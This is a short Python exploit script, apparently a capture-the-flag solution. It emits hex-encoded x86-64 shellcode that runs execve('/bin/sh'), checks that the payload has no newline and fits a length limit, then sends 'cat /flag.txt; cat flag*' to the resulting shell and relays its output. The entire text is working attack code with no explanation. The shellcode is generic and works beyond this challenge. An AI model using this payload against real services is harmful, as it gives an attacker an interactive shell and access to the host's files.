import sys,os,time,select
sc=bytes.fromhex('4831f65648bf2f2f62696e2f736857545f6a3b58990f05')
assert b'\n' not in sc and len(sc)<0xff
o=sys.stdout.buffer
o.write(sc+b'\n');o.flush()
time.sleep(1)
o.write(b'cat /flag.txt; cat flag*\n');o.flush()
end=time.time()+5
while time.time()<end:
    r,_,_=select.select([sys.stdin.buffer],[],[],1)
    if r:
        d=os.read(0,4096)
        if not d:break
        sys.stderr.buffer.write(d);sys.stderr.flush()
